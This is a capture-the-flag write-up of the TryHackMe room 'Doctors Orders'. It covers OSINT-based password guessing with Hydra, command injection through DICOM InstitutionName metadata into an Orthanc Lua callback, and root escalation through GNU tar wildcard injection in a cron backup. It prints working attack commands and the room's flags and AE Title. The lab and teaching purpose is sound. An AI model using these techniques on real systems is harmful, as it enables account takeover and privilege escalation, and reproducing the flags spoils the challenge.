# SQ3: Doctors Orders

Platform: TryHackMe  
Event: Sidequests 2026 — Advent of Cyber 2026  
Difficulty: Medium  
Category: OSINT, DICOM, Command Injection, Linux Privilege Escalation  
Room: [SQ3: Doctors Orders](https://tryhackme.com/)

> This write-up documents the investigation and exploitation path completed in the authorised TryHackMe lab. The target IP is assigned dynamically, so replace `TARGET` with the IP shown in your active room session. Do not run these techniques against systems you do not own or have permission to test.

## Overview

Doctors Orders starts as an OSINT investigation into suspicious activity around Cypher Creek Clinic. The trail leads from public social-media posts to a private PeakBook account, then to a leaked DICOM configuration. A vulnerable Orthanc storage workflow allows command execution through untrusted DICOM metadata. Finally, a root-owned backup cron job can be abused through GNU tar wildcard injection.

The main stages were:

1. Identify the suspicious user through Cypher Creek's connected platforms.
2. Build a targeted password list from the user's public posts and access PeakBook.
3. Find the DICOM Called AE Title in a private message attachment.
4. Send a crafted DICOM object and obtain command execution as `orthanc`.
5. Exploit the root backup cron job and retrieve the root flag.

## Flags

| Question | Answer |
|---|---|
| AE Title | `CCPACS7QK2XM4RT9` |
| `user.txt` | `THM{th1s_institut1on_run5_sh3lls}` |
| `root.txt` | `THM{d4shing_thr0ugh_th3_sh3ll}` |

## 1. Initial Reconnaissance

I started by scanning the active target to identify exposed services.

```bash
export TARGET=10.49.179.34

nmap -Pn -sC -sV -p- -oN nmap.txt "$TARGET"
```

The important services for this room were:

| Port | Service | Relevance |
|---|---|---|
| 22 | SSH | Remote administration |
| 8080 | HTTP | Cypher Creek web portal |
| 11112 | DICOM | Medical-imaging service |

The web portal was available at:

```text
http://TARGET:8080/
```

The DICOM service on port `11112` was particularly interesting. DICOM (Digital Imaging and Communications in Medicine) is used to store and exchange medical images and related metadata.

## 2. OSINT — Identifying the Attacker

The Cypher Creek portal linked several fictional services, including:

- Town Cryer — public forum and member profiles.
- Handle Hunter — username lookup across platforms.
- Trekkie — activity and route information.
- PeakBook — private social network.

I searched Handle Hunter for the suspicious handle:

```text
RidgeRunner_84
```

The username appeared on Town Cryer and Trekkie, while its PeakBook profile was private.

### Town Cryer clues

The public profile and forum posts provided several useful clues:

- The user described an interest in long walks and local history.
- Posts referred to walking around Clinic Road and observing the area.
- In a discussion about password managers, the user admitted reusing the same login for years.
- Another post mentioned a favourite dessert, cherry pie, and a former dog named after it.

### Trekkie activity

The Trekkie profile contained repeated walking activity around the clinic, supporting the suspicion that the account owner was monitoring the area.

The combination of the location references, password-reuse admission, and cherry-pie clue gave me a focused lead for the private account.

## 3. Building a Targeted Wordlist

Rather than testing an enormous generic password list, I used the public profile as the source for likely password material.

CeWL can extract words from a website:

```bash
cewl -d 2 -m 3 --lowercase \
  -w words.txt \
  http://$TARGET:8080/towncryer/member/RidgeRunner_84
```

The most relevant seed word was:

```text
cherrypie
```

The forum discussion also hinted at passwords built from a memorable word followed by a year. I generated candidate variations from that clue and tested the single high-confidence username rather than spraying every account on the portal.

The PeakBook login form could be inspected with:

```bash
curl -s http://$TARGET:8080/peakbook/ | grep -E 'form|input|name='
```

The form used the POST parameters `login` and `password`. After confirming the invalid-login response, I tested the targeted candidate list with Hydra:

```bash
printf '%s\\n' 'RidgeRunner_84' > users.txt

hydra -L users.txt -P rr_mangled.txt "$TARGET" -s 8080 -f \
  http-post-form \
  "/peakbook/:login=^USER^&password=^PASS^:Incorrect email/username or password" -I
```

The recovered PeakBook credential was:

```text
Username: RidgeRunner_84
Password: Cherrypie1991
```

The password matched the public clues: a favourite word combined with a year.

## 4. PeakBook — Finding the DICOM Configuration

After logging in to PeakBook, I checked the private messages. A conversation between Ben Dit (the person behind `RidgeRunner_84`) and Dr Will Wellby revealed an extortion attempt.

Ben pressured the doctor into photographing the X-ray workstation's DICOM destination configuration. The attachment showed the RadiantView Modality Console and exposed the DICOM connection details.

The two AE Titles were:

```text
Calling AE Title: HAYWRD_XR1
Called AE Title:  CCPACS7QK2XM4RT9
```

The room asks for the **Called AE Title**.

An Application Entity (AE) Title identifies a DICOM application endpoint. The Calling AE Title identifies the sending workstation; the Called AE Title identifies the destination service.

## 5. DICOM Enumeration

I installed DCMTK, which provides command-line utilities for communicating with DICOM services.

```bash
sudo apt update
sudo apt install dcmtk -y
```

I first tested whether the target accepted a DICOM association:

```bash
echoscu -v "$TARGET" 11112 \
  -aet HAYWRD_XR1 \
  -aec CCPACS7QK2XM4RT9
```

The association and C-ECHO request succeeded. This confirmed that the AE Titles and network endpoint were correct.

The next relevant operation was C-STORE. It allows a DICOM client to send an imaging object to a storage service. The room's Orthanc instance accepted a crafted storage object, which made its metadata-processing workflow the next area to investigate.

## 6. Initial Foothold — DICOM Metadata Command Injection

DICOM objects contain metadata tags. One important tag is:

```text
(0008,0080) InstitutionName
```

The vulnerable Orthanc workflow processed this value unsafely. The custom Lua callback in `archive.lua` passed the tag value into a shell command through `os.execute()` without safe handling.

I used Python's `pydicom` library to create a valid Secondary Capture DICOM object:

```bash
python3 -m pip install pydicom numpy
```

Example structure for a test object:

```python
import numpy as np
import pydicom
from pydicom.dataset import FileMetaDataset
from pydicom.uid import (
    generate_uid,
    SecondaryCaptureImageStorage,
    ExplicitVRLittleEndian,
)

file_meta = FileMetaDataset()
file_meta.MediaStorageSOPClassUID = SecondaryCaptureImageStorage
file_meta.MediaStorageSOPInstanceUID = generate_uid()
file_meta.TransferSyntaxUID = ExplicitVRLittleEndian

ds = pydicom.dataset.FileDataset(
    "probe.dcm", {}, file_meta=file_meta, preamble=b"\\0" * 128
)

ds.PatientName = "Test^Patient"
ds.PatientID = "TEST001"
ds.Modality = "OT"
ds.StudyInstanceUID = generate_uid()
ds.SeriesInstanceUID = generate_uid()
ds.SOPInstanceUID = file_meta.MediaStorageSOPInstanceUID
ds.SOPClassUID = SecondaryCaptureImageStorage

ds.is_little_endian = True
ds.is_implicit_VR = False
ds.Rows = 8
ds.Columns = 8
ds.SamplesPerPixel = 1
ds.PhotometricInterpretation = "MONOCHROME2"
ds.BitsAllocated = 8
ds.BitsStored = 8
ds.HighBit = 7
ds.PixelRepresentation = 0
ds.PixelData = np.zeros((8, 8), dtype=np.uint8).tobytes()

# In the authorised lab, this metadata field was the vulnerable input.
ds.InstitutionName = "TEST-INSTITUTION"

ds.save_as("probe.dcm", write_like_original=False)
```

The object can be sent using DCMTK's `storescu`:

```bash
storescu -v \
  -aet HAYWRD_XR1 \
  -aec CCPACS7QK2XM4RT9 \
  "$TARGET" 11112 \
  probe.dcm
```

For the exploit, I changed the `InstitutionName` value to a command-injection test payload and then to a callback/reverse-shell payload, keeping the test within the TryHackMe environment. The important point was that this tag was passed into a shell command by the server-side Lua callback.

The resulting command execution ran as the Orthanc service account:

```text
uid=116(orthanc) gid=123(orthanc)
```

This was a foothold as `orthanc`, not root.

## 7. Retrieving the User Flag

After obtaining command execution, I checked the service account's flag location:

```bash
cat /var/lib/orthanc/user.txt
```

User flag:

```text
THM{th1s_institut1on_run5_sh3lls}
```

## 8. Privilege Escalation — Root Backup Cron Job

With access as `orthanc`, I enumerated scheduled tasks and inspected the backup configuration.

```bash
cat /etc/cron.d/orthanc-backup
cat /opt/cypher-imaging/bin/backup-archive.sh
```

The cron entry ran the backup script as root every five minutes:

```cron
*/5 * * * * root /opt/cypher-imaging/bin/backup-archive.sh >/dev/null 2>&1
```

The script contained:

```bash
#!/bin/bash
cd /var/lib/orthanc/archive && \\
tar czf /var/backups/orthanc-archive.tgz *
```

The archive directory was writable by the `orthanc` account. Because the root-owned script passed a bare wildcard to `tar`, specially named files in that directory could be expanded into command-line options.

GNU tar supports options such as:

- `--checkpoint`
- `--checkpoint-action`

This is the classic **tar wildcard injection** technique.

### Preparing the payload

In the writable archive directory, I created a script that would copy the root flag into a location readable by the current account:

```bash
cd /var/lib/orthanc/archive

cat > shell.sh << 'EOF'
#!/bin/bash
cp /root/root.txt /var/lib/orthanc/archive/root_flag.txt
chmod 644 /var/lib/orthanc/archive/root_flag.txt
EOF

chmod +x shell.sh

touch -- '--checkpoint=1'
touch -- '--checkpoint-action=exec=sh shell.sh'
```

When the scheduled root backup ran, the wildcard expansion caused `tar` to interpret the crafted filenames as options. The checkpoint action executed `shell.sh` with root privileges.

I then retrieved the copied flag:

```bash
cat /var/lib/orthanc/archive/root_flag.txt
```

Root flag:

```text
THM{d4shing_thr0ugh_th3_sh3ll}
```

## 9. Attack Chain

```text
Cypher Creek web portal
        |
        v
Town Cryer + Handle Hunter + Trekkie
        |
        v
Identify RidgeRunner_84
        |
        v
OSINT-derived wordlist + password reuse
        |
        v
PeakBook account access (Ben Dit)
        |
        v
Private messages with Dr Will
        |
        v
DICOM configuration disclosure
        |
        v
Called AE Title + DICOM service (11112)
        |
        v
Crafted DICOM C-STORE
        |
        v
InstitutionName command injection
        |
        v
Command execution as orthanc
        |
        v
user.txt
        |
        v
Root cron + writable archive directory
        |
        v
GNU tar wildcard injection
        |
        v
root.txt
```

## 10. Key Lessons

- **OSINT can expose attack paths:** Public posts can reveal routines, personal interests, and password hints.
- **Password reuse magnifies risk:** A password reused between a public-facing account and a private service can turn a small OSINT clue into account access.
- **DICOM metadata is untrusted input:** Every tag received from an external modality must be validated and safely handled.
- **Do not concatenate untrusted data into shell commands:** The Lua callback should use safe APIs and strict input handling rather than passing metadata to `os.execute()`.
- **Restrict DICOM associations:** PACS services should only accept known modalities and trusted hosts, with appropriate authentication and network segmentation.
- **Audit root automation:** A privileged cron job should not process attacker-controlled files from a directory writable by a service account.
- **Avoid bare wildcards in privileged scripts:** Use safe file-list handling and least privilege when creating backups.

## Completion

The investigation connected OSINT, password reuse, DICOM protocol behaviour, command injection, and Linux privilege escalation. The initial foothold was obtained through unsafe handling of DICOM metadata, while the final privilege escalation came from a root-owned backup job vulnerable to tar wildcard injection.

Both flags were recovered, completing **SQ3: Doctors Orders**, the third Side Quest of Advent of Cyber 2026.

---

Write-up by **LordKraken**
